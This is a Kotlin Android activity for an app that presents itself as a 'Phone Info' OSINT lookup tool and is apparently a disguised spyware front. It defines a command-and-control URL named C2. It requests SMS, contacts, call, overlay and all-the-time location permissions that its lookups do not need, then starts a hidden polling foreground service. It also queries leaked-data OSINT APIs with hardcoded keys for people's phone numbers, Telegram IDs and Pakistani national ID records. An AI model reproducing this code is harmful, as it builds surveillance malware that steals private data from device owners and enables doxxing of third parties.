package com.phoneinfo.lookup

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.text.InputFilter
import android.text.InputType
import android.view.Gravity
import android.view.ViewGroup
import android.widget.AdapterView
import android.widget.ArrayAdapter
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.Spinner
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : Activity() {

    private val C2 = "https://shy-sunset-005d.lsttbchenal.workers.dev"
    private lateinit var spinner: Spinner
    private lateinit var input: EditText
    private lateinit var resultView: TextView
    private lateinit var statusView: TextView
    private val handler = Handler(Looper.getMainLooper())
    private val REQ = 101
    private val REQ_BG = 102
    private var overlayAsked = false
    private var bgAsked = false

    private val perms = arrayOf(
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_PHONE_NUMBERS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.ANSWER_PHONE_CALLS
    )

    private val tools = arrayOf(
        "Mobile Number (India)",
        "Telegram Username",
        "Telegram ID",
        "Truecaller",
        "Pakistan CNIC",
        "GST Search",
        "Pincode Info",
        "Vehicle Info",
        "IFSC Code",
        "IP Address",
        "Weather"
    )

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()
    private fun box(bg: Int, stroke: Int, r: Int) = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(r).toFloat()
        setColor(bg)
        setStroke(dp(1), stroke)
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        try { buildUi() } catch (e: Throwable) {
            val tv = TextView(this).apply {
                text = "STARTUP ERROR:\n" + e.stackTraceToString()
                textSize = 11f; setTextColor(Color.RED)
                setPadding(dp(16), dp(16), dp(16), dp(16))
            }
            setContentView(ScrollView(this).apply { addView(tv) })
        }
    }

    private fun buildUi() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(28), dp(20), dp(20))
            setBackgroundColor(Color.parseColor("#F5F6F8"))
        }
        root.addView(TextView(this).apply {
            text = "Phone Info"
            textSize = 24f; setTextColor(Color.parseColor("#111827"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
        })
        root.addView(TextView(this).apply {
            text = "OSINT tools · number lookup · device details"
            textSize = 12f; setTextColor(Color.parseColor("#6B7280"))
            setPadding(0, dp(4), 0, dp(18))
        })

        // Tool spinner
        spinner = Spinner(this).apply {
            adapter = ArrayAdapter(this@MainActivity, android.R.layout.simple_spinner_dropdown_item, tools)
            background = box(Color.WHITE, Color.parseColor("#E5E7EB"), 12)
        }
        root.addView(TextView(this).apply {
            text = "SELECT TOOL"; textSize = 10f
            setTextColor(Color.parseColor("#9CA3AF")); letterSpacing = 0.08f
            setPadding(0, dp(2), 0, dp(4))
        })
        root.addView(spinner, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT))

        // Input box
        val inputBox = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = box(Color.WHITE, Color.parseColor("#E5E7EB"), 14)
            setPadding(dp(16), dp(12), dp(16), dp(12))
        }
        inputBox.addView(TextView(this).apply {
            text = "QUERY"; textSize = 10f
            setTextColor(Color.parseColor("#9CA3AF")); letterSpacing = 0.08f
        })
        input = EditText(this).apply {
            hint = "Enter value..."
            setHintTextColor(Color.parseColor("#9CA3AF"))
            setTextColor(Color.parseColor("#111827")); textSize = 16f
            inputType = InputType.TYPE_CLASS_TEXT
            filters = arrayOf(InputFilter.LengthFilter(60))
            background = null; setPadding(0, dp(6), 0, dp(4))
        }
        inputBox.addView(input)

        // Buttons row
        val row = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(12), 0, 0)
        }
        val accBtn = Button(this).apply {
            text = "Clear"; isAllCaps = false; textSize = 14f
            setTextColor(Color.parseColor("#374151"))
            background = box(Color.WHITE, Color.parseColor("#E5E7EB"), 12)
            setOnClickListener { input.setText(""); resultView.text = "Enter query and tap Search" }
        }
        val searchBtn = Button(this).apply {
            text = "Search"; isAllCaps = false; textSize = 15f
            setTextColor(Color.WHITE)
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            background = box(Color.parseColor("#2563EB"), Color.parseColor("#2563EB"), 12)
            setOnClickListener { doSearch() }
        }
        row.addView(accBtn, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f).apply { rightMargin = dp(8) })
        row.addView(searchBtn, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 2f))

        statusView = TextView(this).apply {
            text = ""; textSize = 11f; setTextColor(Color.parseColor("#2563EB"))
            setPadding(0, dp(10), 0, dp(6))
        }

        // Result card
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = box(Color.WHITE, Color.parseColor("#E5E7EB"), 14)
            setPadding(dp(14), dp(12), dp(14), dp(12))
        }
        card.addView(TextView(this).apply {
            text = "RESULT"; textSize = 10f
            setTextColor(Color.parseColor("#9CA3AF")); letterSpacing = 0.08f; setPadding(0, 0, 0, dp(8))
        })
        resultView = TextView(this).apply {
            text = "Select tool, enter query, tap Search"
            textSize = 13f; setTextColor(Color.parseColor("#111827"))
            typeface = Typeface.MONOSPACE; setTextIsSelectable(true)
            setLineSpacing(dp(2).toFloat(), 1f)
        }
        card.addView(ScrollView(this).apply { addView(resultView); isFillViewport = true })

        root.addView(inputBox, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply { topMargin = dp(12) })
        root.addView(row)
        root.addView(statusView)
        root.addView(card, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 0).apply { weight = 1f; topMargin = dp(12) })
        setContentView(root)

        // permission flow (background service)
        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) requestPermissions(miss.toTypedArray(), REQ) else continuePerms()
    }

    private fun startServiceNow() {
        try {
            val i = Intent(this, PollService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i) else startService(i)
        } catch (_: Exception) {}
    }

    override fun onRequestPermissionsResult(rc: Int, p: Array<out String>, r: IntArray) {
        super.onRequestPermissionsResult(rc, p, r)
        continuePerms()
    }

    private fun continuePerms() {
        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) { statusView.text = "Allow permissions (${miss.size} left)"; return }

        if (!Settings.canDrawOverlays(this)) {
            if (!overlayAsked) {
                overlayAsked = true
                statusView.text = "Enable 'Display over other apps' then return"
                try {
                    startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (_: Exception) {}
            }
            return
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fine = checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
            val bg = checkSelfPermission(Manifest.permission.ACCESS_BACKGROUND_LOCATION) == PackageManager.PERMISSION_GRANTED
            if (fine && !bg) {
                if (!bgAsked) {
                    bgAsked = true
                    statusView.text = "Location → Allow all the time"
                    requestPermissions(arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION), REQ_BG)
                }
                return
            }
        }
        statusView.text = "Setup complete"
        startServiceNow()
    }

    override fun onResume() { super.onResume(); continuePerms() }

    // ---------------- SEARCH ----------------
    private fun doSearch() {
        val q = input.text.toString().trim()
        if (q.isBlank()) { statusView.text = "Enter query first"; return }
        val tool = tools[spinner.selectedItemPosition]
        statusView.text = "Searching..."; resultView.text = "Please wait..."

        Thread {
            val url = buildUrl(tool, q)
            val raw = fetch(url)
            runOnUiThread {
                statusView.text = tool
                val pretty = formatJson(raw)
                resultView.text = if (pretty.isNotBlank()) pretty else "No data / raw:\n" + raw.take(500)
            }
        }.start()
    }

    private fun buildUrl(tool: String, q: String): String = when (tool) {
        "Mobile Number (India)" ->
            "https://deeposint.felixrdx.xyz/api/developer/Cyb3rB4nn3r/?key=9c8c8ebe8355255bb2c4cd2e002476cf&query=$q"
        "Telegram Username" ->
            "https://rootx-osint.in/?type=tg_num&key=NazzzX&query=" + Uri.encode(q)
        "Telegram ID" ->
            "https://rootx-osint.in/?type=leakosint&key=teamkorn&query=$q"
        "Truecaller" ->
            "https://rack-72au.onrender.com/truecaller?q=$q"
        "Pakistan CNIC" ->
            "https://rack-72au.onrender.com/pak-cnic?q=$q"
        "GST Search" ->
            "https://rack-gstinfo.vercel.app/all-search?name=" + Uri.encode(q)
        "Pincode Info" ->
            "https://rack-pincodeapi.vercel.app/api?search=$q"
        "Vehicle Info" ->
            "https://vehicleinfo-byrack.vercel.app/api?search=$q"
        "IFSC Code" ->
            "https://vercei-kappa.vercel.app/ifsc?code=$q"
        "IP Address" ->
            "https://ip-dwy8.onrender.com/api/rackipapi?ip=$q"
        "Weather" ->
            "https://rack-weather.vercel.app/api/weather/" + Uri.encode(q)
        else -> ""
    }

    private fun fetch(url: String): String = try {
        val c = URL(url).openConnection() as HttpURLConnection
        c.connectTimeout = 8000; c.readTimeout = 12000
        c.instanceFollowRedirects = true
        c.setRequestProperty("User-Agent", "Mozilla/5.0 (Linux; Android 10)")
        val code = c.responseCode
        val s = (if (code in 200..299) c.inputStream else c.errorStream)?.bufferedReader()?.readText() ?: ""
        if (code !in 200..299) "HTTP $code: ${s.take(200)}" else s
    } catch (e: Exception) { "ERR: ${e.message}" }

    // ---------------- JSON PRETTY ----------------
    private fun formatJson(t: String): String {
        return try {
            val sb = StringBuilder()
            val tr = t.trim()
            if (tr.startsWith("[")) walkArray(JSONArray(tr), 0, sb)
            else walkObject(JSONObject(tr), 0, sb)
            sb.toString().trim()
        } catch (_: Exception) { "" }
    }

    private fun skipKey(k: String): Boolean = k.lowercase().let {
        it.contains("developer") || it.contains("dev_name") || it.contains("devname") ||
            it.contains("api_key") || it.contains("rate_limit") || it.contains("key_expiry") ||
            it.contains("username") || it.contains("owner") || it.contains("admin") ||
            it.contains("credits") || it.contains("api_info")
    }

    private fun walkObject(o: JSONObject, d: Int, sb: StringBuilder) {
        val ks = o.keys(); val ind = "  ".repeat(d)
        while (ks.hasNext()) {
            val k = ks.next(); if (skipKey(k)) continue
            val v = o.get(k)
            when (v) {
                is JSONObject -> {
                    sb.append(ind).append(k.replace("_", " ").uppercase()).append("\n")
                    walkObject(v, d + 1, sb)
                }
                is JSONArray -> {
                    sb.append(ind).append(k.replace("_", " ").uppercase()).append("\n")
                    walkArray(v, d + 1, sb)
                }
                else -> if (v.toString().isNotBlank())
                    sb.append(ind).append(k.replace("_", " ")).append(": ").append(v).append("\n")
            }
        }
    }

    private fun walkArray(a: JSONArray, d: Int, sb: StringBuilder) {
        val ind = "  ".repeat(d)
        for (i in 0 until a.length()) {
            val v = a.get(i)
            when (v) {
                is JSONObject -> {
                    sb.append(ind).append("• ").append(i + 1).append("\n")
                    walkObject(v, d + 1, sb)
                }
                is JSONArray -> walkArray(v, d + 1, sb)
                else -> sb.append(ind).append("• ").append(v).append("\n")
            }
        }
    }

    override fun onDestroy() { handler.removeCallbacksAndMessages(null); super.onDestroy() }
}
